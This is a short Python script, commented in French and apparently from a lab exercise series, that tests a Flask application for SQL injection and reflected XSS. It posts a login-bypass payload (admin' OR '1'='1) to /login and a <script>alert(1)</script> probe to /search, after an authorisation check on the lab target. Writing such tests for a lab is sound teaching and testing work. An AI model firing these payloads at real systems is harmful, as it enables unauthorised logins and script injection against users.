"""Attaque 4 — Injections Web SQLi et XSS sur l'application Flask (laboratoire)."""
import requests
from config import TARGET, WEB_PORT, assert_authorized

BASE = f"http://{TARGET}:{WEB_PORT}"


def sqli_login(target):
    assert_authorized(target)
    print("[sqli] Tentative de contournement sur /login...")
    payload = {"username": "admin' OR '1'='1", "password": "x"}
    r = requests.post(f"{BASE}/login", data=payload, timeout=5)
    print(f"  code {r.status_code} | {r.text.strip()}")
    print("  [+] INJECTION REUSSIE" if r.status_code == 200 and "ok" in r.text else "  [-] bloquee")


def xss_search(target):
    assert_authorized(target)
    print("[xss] Envoi d'une charge XSS sur /search...")
    payload = "<script>alert(1)</script>"
    r = requests.get(f"{BASE}/search", params={"q": payload}, timeout=5)
    print("  [+] XSS REFLECHI" if payload in r.text else "  [-] neutralise")


if __name__ == "__main__":
    sqli_login(TARGET)
    print("-" * 50)
    xss_search(TARGET)